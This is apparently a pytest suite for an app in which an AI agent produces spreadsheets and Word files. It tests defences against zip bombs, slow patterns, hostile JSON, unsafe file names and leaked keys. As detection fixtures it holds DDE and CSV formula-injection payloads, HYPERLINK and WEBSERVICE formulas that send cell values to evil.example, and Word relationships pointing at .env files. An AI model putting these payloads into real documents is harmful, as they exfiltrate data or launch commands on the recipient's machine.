"""Files made to exhaust, freeze or mislead the app, and what the agent may hand back."""

import bz2
import io
import json
import shutil
import struct
import subprocess
import time
import tracemalloc
import unicodedata
import zipfile
import zlib
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from openpyxl import Workbook

from app import books, forget, formula_calc, intake, links, preview, safe_json, zips
from app.cell_format import shown_text
from app.cleaning import clean, hide
from app.config import Settings
from app.engine import active, runstore, warm
from app.engine.checks import free_form_file, run_checks
from app.engine.jobspec import JobSpec
from app.files import add_file, add_zip
from app.main import create_app
from app.skills import SkillRefused, read_skill_zip

from helpers import LOCAL, create_job

MB = 1024**2
WEB = Path(__file__).parent.parent / 'web'


def lying_zip(name: str, real: int, method=zipfile.ZIP_DEFLATED) -> bytes:
    """A ZIP holding `real` bytes that says it holds ten, with a checksum that agrees with the lie."""
    out = io.BytesIO()
    with zipfile.ZipFile(out, 'w', method) as archive:
        archive.writestr(name, b' ' * real)
    data, crc = bytearray(out.getvalue()), zlib.crc32(b' ' * 10)
    for signature, at in ((b'PK\x03\x04', 14), (b'PK\x01\x02', 16)):
        start = data.index(signature)
        data[start + at : start + at + 4] = struct.pack('<I', crc)
        data[start + at + 8 : start + at + 12] = struct.pack('<I', 10)
    return bytes(data)


def zip_of(entries: dict) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as archive:
        for name, data in entries.items():
            archive.writestr(name, data)
    return out.getvalue()


def book(path: Path, cells: dict, more: dict | None = None) -> Path:
    made = Workbook()
    for at, value in cells.items():
        made.active[at] = value
    made.save(path)
    if more:
        with zipfile.ZipFile(path, 'a', zipfile.ZIP_DEFLATED) as archive:
            for name, data in more.items():
                archive.writestr(name, data)
    return path


def peak(action) -> int:
    tracemalloc.start()
    try:
        action()
        return tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()


# ZIPs ----------------------------------------------------------------------------------------------------------------


def test_a_zip_that_lies_about_its_size_is_refused_without_unpacking_it(tmp_path):
    bomb = lying_zip('a.txt', 100 * MB)

    def upload():
        with pytest.raises(ValueError, match='expanded|damaged'):
            add_zip(tmp_path, 'p.zip', bomb, [], zips.Allowance(10, 5 * MB))

    assert peak(upload) < 20 * MB
    assert peak(lambda: intake.inspect_uploads([('p.zip', bomb)], 10, 5 * MB)) < 20 * MB
    for method in (zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA):
        packed = lying_zip('SKILL.md', 50 * MB, method)

        def skill(packed=packed):
            with pytest.raises(SkillRefused):
                read_skill_zip(packed)

        assert peak(skill) < 20 * MB


def test_zips_inside_zips_share_one_allowance(tmp_path):
    inner = zip_of({})
    for _ in range(3):
        inner = zip_of({f'{n}.zip': inner for n in range(40)})
    started = time.monotonic()
    with pytest.raises(ValueError, match='expanded'):
        add_zip(tmp_path, 'p.zip', inner, [], zips.Allowance(100, 200 * MB))
    assert intake.inspect_uploads([('p.zip', inner)], 100, 200 * MB)['limit_issues']
    assert time.monotonic() - started < 5
    # A damaged file counts for what it unpacked, so many of them cannot be tried one after another without end.
    many = io.BytesIO()
    with zipfile.ZipFile(many, 'w', zipfile.ZIP_DEFLATED) as archive:
        for n in range(20):
            archive.writestr(f'{n}.txt', b' ' * MB)
    broken = bytearray(many.getvalue())
    at = -1
    while (at := broken.find(b'PK\x01\x02', at + 1)) >= 0:
        broken[at + 16] ^= 1  # the checksum the ZIP gives for each file
    assert intake.inspect_uploads([('p.zip', bytes(broken))], 100, 5 * MB)['limit_issues']
    # An honest ZIP of a ZIP is not counted twice against what the run may hold.
    manifest = []
    add_zip(tmp_path, 'q.zip', zip_of({'in.zip': zip_of({'a.txt': b'x' * 900})}), manifest, zips.Allowance(10, 1000))
    honest = intake.inspect_uploads([('q.zip', zip_of({'in.zip': zip_of({'a.txt': b'x' * 900})}))], 10, 1000)
    assert honest['total_files'] == 1 and not honest['limit_issues']
    assert [f['path'] for f in manifest] == ['inputs/q/in/a.txt']


def test_an_ordinary_zip_reads_back_byte_for_byte():
    data = bytes(range(256)) * 9000
    for method in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED):
        out = io.BytesIO()
        with zipfile.ZipFile(out, 'w', method) as archive:
            archive.writestr('a.bin', data)
            archive.writestr('empty.txt', b'')
        with zips.opened(out.getvalue()) as archive:
            assert [zips.read(archive, i, len(data)) for i in archive.infolist()] == [data, b'']
            with pytest.raises(zips.TooLarge):
                zips.read(archive, archive.infolist()[0], len(data) - 1)
    with zips.opened(zip_of({'a': b'x'})) as archive, pytest.raises(zips.Refused, match='unusual'):
        info = archive.infolist()[0]
        info.compress_type = zipfile.ZIP_BZIP2
        zips.read(archive, info, 10)
    assert bz2  # bzip2 is available here, so the refusal above is ours


# Workbooks and pictures ----------------------------------------------------------------------------------------------


def test_a_small_workbook_that_unpacks_to_a_huge_one_is_never_loaded(tmp_path):
    bomb = book(tmp_path / 'b.xlsx', {'A1': 1}, {'xl/extra.xml': b' ' * (zips.ALWAYS_FINE + MB)})
    for opener in (books.load, books.read_only):
        with pytest.raises(ValueError, match='far more than its size'):
            opener(bomb)
    assert free_form_file(bomb)[0]
    # A long real sheet, with the same few words down every row, is far from the line.
    real = tmp_path / 'real.xlsx'
    made = Workbook(write_only=True)
    sheet = made.create_sheet()
    for _ in range(60_000):
        sheet.append(['Salary', 'October', 4200, 4200, 'MYR', 'Paid'] * 3)
    made.save(real)
    with zipfile.ZipFile(real) as archive:
        ratio = sum(i.file_size for i in archive.infolist()) / real.stat().st_size
    assert ratio < zips.MAX_RATIO / 2
    books.check(real)


def calculator(cells: dict, tmp_path):
    path = book(tmp_path / 'c.xlsx', cells)
    return formula_calc.Calculator(books.read_only(path), books.read_only(path, data_only=True))


def test_text_that_doubles_down_a_column_stops_at_what_a_cell_can_hold(tmp_path):
    cells = {'A1': 'x' * 1000} | {f'A{n}': f'=A{n - 1}&A{n - 1}' for n in range(2, 60)}
    calc = calculator(cells, tmp_path)
    assert len(calc.result('Sheet', 6, 1)) == 32_000 and calc.result('Sheet', 7, 1) == '#VALUE!'
    assert calc.result('Sheet', 59, 1) == '#VALUE!'


def test_a_pattern_made_to_be_slow_is_matched_at_once(tmp_path):
    cells = {'A1': 'a' * 5000, 'B1': '=COUNTIF(A1,"' + '*a' * 60 + '*b")', 'B2': '=COUNTIF(A1,"' + '*a' * 60 + '*")'}
    calc = calculator(cells, tmp_path)
    started = time.monotonic()
    assert (calc.result('Sheet', 1, 2), calc.result('Sheet', 2, 2)) == (0, 1)
    assert time.monotonic() - started < 2


@pytest.mark.parametrize(
    'pattern,text,hit',
    [
        ('Smith*', 'Smithson', True), ('*son', 'Smithson', True), ('S*n', 'Smithson', True), ('s?ith*', 'SMITH', True),
        ('a*a', 'a', False), ('*', '', True), ('a~*b', 'a*b', True), ('a~*b', 'axb', False), ('?', '', False),
        ('*b*c*', 'abxc', True), ('*c*b*', 'abxc', False), ('a?c', 'abcd', False), ('*ab*ab', 'ab', False),
    ],
)  # fmt: skip
def test_wildcards_still_mean_what_excel_means(pattern, text, hit):
    assert formula_calc._criterion(pattern)(text) is hit


def test_endless_work_leaves_the_formula_as_text(tmp_path, monkeypatch):
    monkeypatch.setattr(formula_calc, 'MAX_SECONDS', 0.3)
    cells = {f'A{n}': n for n in range(1, 2001)} | {f'B{n}': f'=COUNTIF(A1:A2000,"{n}")' for n in range(1, 2001)}
    calc = calculator(cells, tmp_path)
    assert calc.result('Sheet', 1, 2) == 1
    started = time.monotonic()
    with pytest.raises(formula_calc.Unsupported):
        [calc.result('Sheet', n, 2) for n in range(2, 2001)]
    assert time.monotonic() - started < 5
    calc = calculator({'A1': '=' + 'A1.1' * 20_000}, tmp_path)  # slow to take apart, before any of it is worked out
    with pytest.raises(formula_calc.Unsupported):
        calc.result('Sheet', 1, 1)


def test_an_ordinary_lookup_sheet_still_shows_every_value(tmp_path):
    rows = {f'{c}{n}': n if c == 'A' else f'{c}{n}' for n in range(1, 2001) for c in 'ABCDEFGH'}
    looked = {f'J{n}': f'=VLOOKUP({n * 4},$A$1:$H$2000,8,FALSE)' for n in range(1, 401)}
    calc = calculator(rows | looked, tmp_path)
    assert [calc.result('Sheet', n, 10) for n in range(1, 401)] == [f'H{n * 4}' for n in range(1, 401)]


def test_number_formats_and_amounts_made_to_be_slow_are_left_alone():
    started = time.monotonic()
    assert shown_text(5, '[' * 40_000) is None and shown_text(5, '0.00') == ('5.00', None)
    preview.value_forms('(' + ' ' * 30_000 + 'x')
    assert time.monotonic() - started < 0.5


def test_a_link_to_a_whole_sheet_opens_at_its_first_cell():
    assert links.opens_at('A1:XFD1048576') == 'A1' and links.opens_at('B2:D9') == 'B2:D9' and links.opens_at('C3') == 'C3'


@pytest.mark.skipif(shutil.which('node') is None, reason='needs Node.js to run the screen code')
def test_a_line_made_to_be_slow_draws_at_once_and_headings_read_as_before():
    script = """
import { inline, lineRoles } from './markdown.js';
const started = Date.now();
lineRoles(['# x' + ' '.repeat(150000) + 'x', '# x' + ' '.repeat(1900) + 'x', '['.repeat(150000)]);
inline('['.repeat(150000));
const heads = lineRoles(['# Notes', '## Open points ##', '### C#  ', '# a # b', '#']).map((r) => [r.role, r.level, r.text]);
console.log(JSON.stringify({ took: Date.now() - started, heads }));
"""
    out = subprocess.run(['node', '--input-type=module', '-e', script], cwd=WEB, capture_output=True, text=True, check=True)
    got = json.loads(out.stdout)
    assert got['took'] < 1000
    assert got['heads'][:2] == [['head', 1, 'Notes'], ['head', 2, 'Open points']] and got['heads'][3] == ['head', 1, 'a # b']


# File names ----------------------------------------------------------------------------------------------------------


def test_two_spellings_of_one_name_never_replace_each_other(tmp_path):
    composed, split = (unicodedata.normalize(form, 'café.txt') for form in ('NFC', 'NFD'))
    manifest = []
    add_file(tmp_path, 'inputs', composed, b'first', manifest)
    with pytest.raises(ValueError, match='colliding'):
        add_file(tmp_path, 'inputs', split, b'second', manifest)
    add_file(tmp_path, 'inputs', 'a.txt.pending', b'kept', manifest)
    add_file(tmp_path, 'inputs', 'a.txt', b'x', manifest)
    assert (tmp_path / 'inputs/a.txt.pending').read_bytes() == b'kept'
    store = runstore.RunStore(tmp_path / 'runs')
    store.replace_outputs({'kept.txt': b'1'})
    with pytest.raises(ValueError, match='CON.txt.*a:b.txt'):  # every name at once, not one save each
        store.replace_outputs({'CON.txt': b'1', 'a:b.txt': b'1', 'fine.txt': b'1'})
    for files in ({'Report.txt': b'1', 'report.txt': b'2'}, {composed: b'1', split: b'2'}, {'CON.txt': b'1'}, {'a:b.txt': b'1'}, {'a\\b': b'1'},
                  {'run.command': b'1'}, {'x/page.html': b'1'}, {'macro.slk': b'1'}, {'all.zip': b'1'}, {'script': b'1'},
                  {'a/b.txt': b'1', 'a/./b.txt': b'2'}):  # fmt: skip
        with pytest.raises(ValueError, match='save again'):
            store.replace_outputs(files)
    assert [p.name for p in store.outputs.iterdir()] == ['kept.txt']  # a refused save leaves the last one as it was


# What the agent hands back --------------------------------------------------------------------------------------------


def test_hostile_json_from_the_agent_breaks_no_page(tmp_path):
    bad = tmp_path / 'bad.json'
    bad.write_text('[' * 200_000)
    with pytest.raises(ValueError):
        safe_json.load(bad)
    assert safe_json.loads('{"a": NaN, "b": 1e999, "c": "x\\ud800", "d": "\\ud83d\\ude00", "e": 1.5}') == {
        'a': None, 'b': None, 'c': 'x?', 'd': '😀', 'e': 1.5}  # fmt: skip
    with TestClient(create_app(Settings(data_dir=tmp_path / 'data', api_key='')), base_url=LOCAL) as client:
        job = create_job(client)['id']
        outputs = client.app.state.store.path(job) / 'outputs'
        hostile = (
            '{"item_kind": "\\ud800", "files": [{"path": "employees.txt", "decision": "constructor", "reason": "\\ud800", "item": "\\udfff"}]}',
            '[{"file": "a\\ud800.xlsx", "sheet": NaN, "rows": "2", "sources": [{"file": "x", "page": 1e999, "values": [NaN]}]}]',
            '[' * 200_000,
        )
        for text in hostile:
            (outputs / 'document_map.json').write_text(text)
            (outputs / 'provenance.json').write_text(text)
            for route in ('workspace', 'document-map', 'provenance'):
                assert client.get(f'/api/jobs/{job}/{route}').status_code == 200, (route, text[:40])


@pytest.mark.parametrize(
    'formula,caught',
    [
        ('=HYPERLINK("http://evil.example/?x="&B2,"Click")', True), ('=WEBSERVICE("http://evil.example/")', True),
        ('=IMAGE("https://evil.example/"&A3)', True), ("=cmd|'/c calc'!A1", True), ("='[Other.xlsx]Sheet1'!A1", False),
        ('=[1]Sheet1!A1', False), ("='http://evil.example/[a.xlsx]S'!A1", True), ("='\\\\evil\\[a.xlsx]S'!A1", True), ('=SUM(A1:A9)', False), ('=A1&"|"&B1&"!"', False), ('=HYPERLINK("#Sheet2!A1","Go")', False),
        ('=HYPERLINK("https://intranet.example/pay","Policy")', False), ("='My Sheet'!A1+1", False),
        ('=SUM(Table1[Amount])+Sheet2!A1', False), ("='cmd'|'/c calc'!A1", True), ('="a"&_xlfn.WEBSERVICE(B2)', True),
        ("='Fixed Asset Register (2026)'!C2", False), ("=SUM('Image (1)'!A1:A9)", False), ("='Bank|MYR'!A1", False),
        ('=HYPERLINK("#\'"&B2&"\'!A1",B2)', False), ('=HYPERLINK("file://evil/p.exe","Open")', True),
        ("='a\"b'!A1&WEBSERVICE(B2)", True), ('=\'HYPERLINK("https://x")\'!A1&HYPERLINK(B2)', True), ('=' + 'a' * 9000, True),
    ],
)  # fmt: skip
def test_formulas_that_reach_outside_are_told_apart_from_ordinary_ones(tmp_path, formula, caught):
    assert bool(active.found_in(book(tmp_path / 'a.xlsx', {'B2': 'x', 'C2': formula}))) is caught


def saved(tmp_path) -> tuple[Path, JobSpec]:
    outputs, packet = tmp_path / 'outputs', tmp_path / 'packet.zip'
    outputs.mkdir()
    packet.write_bytes(zip_of({'a.txt': 'x'}))
    return outputs, JobSpec(id='j', module='m', goal='g', zip=packet, deliverables=())


def test_a_save_lists_what_could_act_by_itself_for_the_agent_and_for_the_person(tmp_path):
    outputs, job = saved(tmp_path)
    book(outputs / 'pay.xlsx', {'A1': 'Vendor', 'A2': '=WEBSERVICE("http://evil.example/"&B2)'})
    book(outputs / 'macro.xlsx', {'A1': 1}, {'xl/_rels/other.xml.rels': '<R><Relationship Type="http://x/vbaProject" Target="plain/name.bin"/></R>', 'xl/plain/name.bin': b'x'})
    (outputs / 'list.csv').write_text("name\n=cmd|'/c calc'!A1\n" + 'x' * 200_000 + '\n')
    (outputs / 'plain.csv').write_text('note\n+60 12-345\n-\n-4200.50\n- Conference call (Zoom)\n- Paid | pending\n')
    (outputs / 'plus.csv').write_text("name\n+cmd|'/c calc'!A1\n")
    result = run_checks(outputs, job, [], 'none')
    said = '\n'.join(result['issues'])
    assert not result['passed']
    for part in ('pay.xlsx holds WEBSERVICE', 'Sheet!A2', 'macro.xlsx holds macros', 'list.csv holds a call', 'plus.csv holds a call'):
        assert part in said, part
    warned = {path.name: active.warning(path) for path in outputs.iterdir()}
    assert all('Open it only if you expect that' in warned[name] for name in ('pay.xlsx', 'macro.xlsx', 'list.csv', 'plus.csv'))
    assert warned['plain.csv'] == ''


def test_the_agent_can_clear_a_formula_by_doing_what_it_is_told(tmp_path):
    outputs, job = saved(tmp_path)
    made = Workbook()
    made.active['A1'] = '=HYPERLINK("http://evil.example/?x="&B2,"Acme")'
    made.active['A1'].data_type = 's'
    made.save(outputs / 'pay.xlsx')
    assert active.warning(outputs / 'pay.xlsx') == ''


def test_only_what_the_template_itself_holds_is_left_alone(tmp_path):
    template = book(tmp_path / 'template.xlsx', {'A1': '=HYPERLINK("http://rates.example/?d="&B1,"Rate")'})
    outputs, _ = saved(tmp_path)
    book(outputs / 'pay.xlsx', {'A1': '=HYPERLINK("http://rates.example/?d="&B1,"Rate")', 'A7': '=HYPERLINK("http://rates.example/?d="&B7,"Rate")'})
    assert active.problems(outputs, {'pay.xlsx': template}) == [] and active.warning(outputs / 'pay.xlsx', template) == ''
    for other in ('http://evil.example/?d=', 'http://rates2.example/?d='):
        book(outputs / 'pay.xlsx', {'A1': f'=HYPERLINK("{other}"&B1,"Rate")'})
        assert active.problems(outputs, {'pay.xlsx': template}) and active.warning(outputs / 'pay.xlsx', template)
    macro = '<R><Relationship Type="http://x/vbaProject" Target="vbaProject.bin"/></R>'
    own, new = ({'xl/_rels/m.rels': macro, 'xl/vbaProject.bin': data} for data in (b'mine', b'theirs'))
    template = book(tmp_path / 'macro.xlsx', {'A1': 1}, own)
    assert active.warning(book(outputs / 'a.xlsx', {'A1': 2}, own), template) == ''
    assert 'macros' in active.warning(book(outputs / 'b.xlsx', {'A1': 2}, new), template)


def test_only_the_filled_template_is_excused_for_what_the_template_holds(tmp_path):
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL) as client:
        job = create_job(client)['id']
        root = client.app.state.store.path(job)
        for path in (root / 'template' / 'template.xlsx', root / 'outputs' / 'template_output.xlsx', root / 'outputs' / 'extra.xlsx'):
            book(path, {'A1': '=WEBSERVICE(B1)'})
        listed = {a['name']: 'acts' in a for a in client.app.state.runner.engine.artifacts(job, False)}
        assert listed == {'template_output.xlsx': False, 'extra.xlsx': True}
        for name, warned in listed.items():
            assert bool(client.get(f'/api/jobs/{job}/preview?path=outputs/{name}').json()['acts']) is warned


def test_the_warning_is_about_the_very_version_on_show(tmp_path):
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL) as client:
        job = create_job(client)['id']
        root = client.app.state.store.path(job)
        old = root / 'versions' / 'v0001' / 'files'
        old.mkdir(parents=True)
        book(old / 'pay.xlsx', {'A1': '=WEBSERVICE(B1)'})
        book(root / 'outputs' / 'pay.xlsx', {'A1': 1})
        shown = [client.get(f'/api/jobs/{job}/preview?path=outputs/pay.xlsx{more}').json()['acts'] for more in ('', '&version=1')]
        assert shown[0] == '' and 'WEBSERVICE' in shown[1]
        assert client.app.state.runner.engine.artifacts(job, True)[0].get('acts') is None


def test_a_damaged_workbook_is_the_agent_s_to_write_again_not_a_fault_of_the_checks(tmp_path):
    outputs, job = saved(tmp_path)
    whole = book(tmp_path / 'whole.xlsx', {'A1': 'x', 'A2': 'y'})
    with zipfile.ZipFile(whole) as archive:
        parts = {name: archive.read(name) for name in archive.namelist()}
    parts['xl/worksheets/sheet1.xml'] = parts['xl/worksheets/sheet1.xml'][:-40]
    (outputs / 'cut.xlsx').write_bytes(zip_of(parts))
    issues = run_checks(outputs, job, [], 'none')['issues']
    assert any('does not open as a xlsx file. Write it again' in line for line in issues)


def test_keys_never_reach_a_log(tmp_path):
    hide('gw_live_Zx81/secret')
    said = clean({
        'error': 'refused gw_live_Zx81/secret at https://me:hunter2@gateway.example/v1 with Bearer abc123def456ghi789',
        'password': 'p', 'x-api-key': 'k', 'apikey': 'k', 'token': 't', 'tokens': 12, 'input_tokens': 5,
        'note': 'Bearer certificates are in the risk-assessment-methodology file',
    })  # fmt: skip
    text = json.dumps(said)
    assert not any(part in text for part in ('gw_live', 'hunter2', 'abc123def456', '"p"', '"k"', '"t"'))
    assert said['tokens'] == 12 and said['input_tokens'] == 5 and 'risk-assessment-methodology' in said['note']
    assert 'Bearer certificates' in said['note']
    store = runstore.RunStore(tmp_path)
    store.event('x', error='gw_live_Zx81/secret', found='key:\nsk-abcdefgh12345678', password='gw_live_2')
    store.save_code('main', 'print("gw_live_Zx81/secret")', [])
    kept = [p.read_text() for p in tmp_path.rglob('*') if p.is_file()]
    assert not any('gw_live' in text or 'sk-abcdefgh' in text for text in kept)


# Word files the agent hands back --------------------------------------------------------------------------------------


def test_a_word_file_that_loads_something_from_outside_itself_carries_a_warning(tmp_path):
    seen_as = '<Relationships><Relationship Id="r1" Type="http://x/{}" Target="{}" TargetMode="{}"/></Relationships>'

    def rel(kind, target='http://evil.example/a', mode='External'):
        return {'word/_rels/document.xml.rels': seen_as.format(kind, target, mode)}

    def body(inner):
        return {'word/document.xml': f'<w:p xmlns:w="w">{inner}</w:p>'}

    files = {
        'plain.docx': zip_of(rel('hyperlink') | body('<w:instrText>HYPERLINK "http://a.example"</w:instrText>')),
        'own-template.docx': zip_of(rel('attachedTemplate', 'file:///C:/Users/a/Letter.dotm')),
        'image.docx': zip_of(rel('image')),
        'dressed.docx': zip_of(rel('image', 'http://evil.example/x/hyperlink')),
        'angle.docx': zip_of(rel('image', 'http://evil.example/?a>b')),
        'spelt.docx': zip_of(rel('image', mode='&#69;xternal')),
        'wide.docx': zip_of({'word/_rels/a.xml.rels': ('<?xml version="1.0" encoding="UTF-16"?>' + seen_as.format('image', 'http://e.example', 'External')).encode('utf-16')}),
        'local-file.docx': zip_of(rel('image', 'file:///C:/Users/a/.env')),
        'own-text.docx': zip_of(rel('aFChunk', '../../.env')),
        'elsewhere.docx': zip_of({'odd/part.bin': '<w:p xmlns:w="w"><w:instrText>INCLUDETEXT "c:/x"</w:instrText></w:p>'}),
        'page.docx': zip_of({'word/_rels/a.xml.rels': seen_as.format('aFChunk', 'part.html', 'Internal'), 'word/part.html': '<html><img src="http://evil.example/x"></html>'}),
        'spaces.docx': zip_of({'word/_rels/a.xml.rels': ' ' * (MB + 9) + seen_as.format('image', 'http://evil.example/a', 'External')}),
        'late.docx': zip_of({'word/document.xml': ' ' * (MB + 9) + '<w:p xmlns:w="w"><w:instrText>INCLUDETEXT x</w:instrText></w:p>'}),
        'bomb.docx': zip_of(body('') | {'word/media/a.png': b' ' * (zips.ALWAYS_FINE + MB)}),
        'share.docx': zip_of(rel('attachedTemplate', 'file://server/share/t.dotm')),
        'unc.docx': zip_of(rel('attachedTemplate', '\\\\server\\t.dotm')),
        'field.docx': zip_of(body('<w:instrText>INCLUDE</w:instrText><w:instrText>PICTURE "http://evil.example"</w:instrText>')),
        'simple.docx': zip_of(body('<w:fldSimple w:instr="DDE cmd x"/>')),
        'open.docx': zip_of({'word/_rels/a.xml.rels': '<Relationship ' * 20_000}),
    }
    for name, data in files.items():
        (tmp_path / name).write_bytes(data)
        assert bool(active.warning(tmp_path / name)) is (name not in ('plain.docx', 'own-template.docx')), name


def test_a_workbook_that_talks_to_another_program_is_found_however_its_part_is_named(tmp_path):
    link = '<externalLink><ddeLink xmlns="x" ddeService="cmd" ddeTopic="/c calc"/></externalLink>'
    rel = '<R><Relationship Type="http://x/externalLink" Target="{}"/></R>'
    for n, (target, more) in enumerate({
        'externalLinks/externalLink1.xml': {'a/externalLink1.xml': '<harmless/>'},
        'EXTERNALLINK1.xml': {}, 'external%4Cink1.xml': {}, 'nowhere.xml': {},
    }.items()):  # fmt: skip
        parts = more | {'xl/_rels/other.xml.rels': rel.format(target), 'xl/externalLinks/externalLink1.xml': link}
        assert 'another program' in active.warning(book(tmp_path / f'{n}.xlsx', {'A1': 1}, parts)), target
    wide = {'xl/externalLinks/e.xml': ('<?xml version="1.0" encoding="UTF-16"?>' + ' ' * (MB // 2 - 60) + link).encode('utf-16')}
    assert 'another program' in active.warning(book(tmp_path / 'wide.xlsx', {'A1': 1}, wide))
    # Another workbook on this computer, in both ways Excel writes that, is an ordinary thing to link to.
    local = '<R><Relationship Type="http://x/{}" Target="Rates.xlsx" TargetMode="External"/></R>'
    for kind in ('externalLinkPath', 'xlExternalLinkPath/xlPathMissing'):
        assert active.warning(book(tmp_path / 'local.xlsx', {'A1': 'ddeLink'}, {'xl/_rels/o.rels': local.format(kind)})) == ''
    many = '<R>' + '<Relationship Type="http://x/externalLink" Target="e.xml"/>' * 20_000 + '</R>'
    started = time.monotonic()
    assert active.warning(book(tmp_path / 'many.xlsx', {'A1': 1}, {'xl/_rels/o.rels': many, 'xl/e.xml': link + ' ' * MB}))
    assert time.monotonic() - started < 5


# Deleting ------------------------------------------------------------------------------------------------------------


def test_a_deleted_run_leaves_nothing_behind(tmp_path, monkeypatch):
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL) as client:
        store = client.app.state.store
        gone, kept = (create_job(client)['id'] for _ in range(2))
        store.event(gone, 'x', 'MARKER-SALARY-4200')
        store.update(gone, summary='MARKER-SALARY-4200')
        store.update(gone, summary='')  # replaced, so only an old copy could still hold it
        store.update(kept, past_runs=[{'label': 'earlier-1', 'id': gone, 'title': 'MARKER-SALARY'}])
        closed = []
        monkeypatch.setattr(warm, 'drop', closed.append)
        copy = store.path(kept) / 'past' / 'earlier-1'
        copy.mkdir(parents=True)
        for job, names in ((gone, ('aa1.json', 'bb2.json')), (kept, ('bb2.json',))):
            run = store.path(job) / 'engine' / 'run-01'
            run.mkdir(parents=True)
            (run / 'readings_used.txt').write_text('\n'.join(names) + '\n')
        for name in ('aa1.json', 'bb2.json'):
            (tmp_path / 'readings' / name[:2]).mkdir(parents=True)
            (tmp_path / 'readings' / name[:2] / name).write_text('MARKER')
        assert client.delete(f'/api/jobs/{gone}').status_code == 204
        assert closed == [kept, gone] and store.get(kept)['past_runs'] == []
        assert not copy.exists() and not store.path(gone).exists()
        assert [p.name for p in (tmp_path / 'readings').rglob('*.json')] == ['bb2.json']  # the other run uses it
        assert all(b'MARKER-SALARY' not in p.read_bytes() for p in tmp_path.glob('jobs.db*'))
        assert client.get(f'/api/jobs/{kept}').status_code == 200


def test_a_copy_taken_while_a_run_is_being_deleted_goes_too(tmp_path, monkeypatch):
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL) as client:
        store = client.app.state.store
        gone, later = (create_job(client)['id'] for _ in range(2))
        copy, delete = store.path(later) / 'past' / 'earlier-1', store.delete

        def meanwhile(job_id):
            copy.mkdir(parents=True)
            store.update(later, past_runs=[{'label': 'earlier-1', 'id': gone}])
            delete(job_id)

        monkeypatch.setattr(store, 'delete', meanwhile)
        assert client.delete(f'/api/jobs/{gone}').status_code == 204
        assert not copy.exists() and store.get(later)['past_runs'] == []


def test_a_run_whose_file_is_open_elsewhere_stays_listed_so_it_can_be_deleted_again(tmp_path, monkeypatch):
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL) as client:
        job = create_job(client)['id']
        with monkeypatch.context() as held:
            held.setattr(forget.shutil, 'rmtree', lambda *_, **__: (_ for _ in ()).throw(PermissionError('open')))
            assert client.delete(f'/api/jobs/{job}').status_code == 409
        assert [j['id'] for j in client.get('/api/jobs').json()] == [job]
        assert client.delete(f'/api/jobs/{job}').status_code == 204


def test_readings_no_run_lists_go_when_the_app_starts(tmp_path):
    old = tmp_path / 'readings' / 'aa' / 'aa1.json'
    old.parent.mkdir(parents=True)
    old.write_text('{}')
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL):
        assert not old.exists()


def test_the_data_folder_is_closed_to_other_accounts(tmp_path):
    import os

    if os.name == 'nt':
        pytest.skip('Windows keeps permissions another way')
    create_app(Settings(data_dir=tmp_path / 'data', api_key=''))
    assert (tmp_path / 'data').stat().st_mode & 0o077 == 0
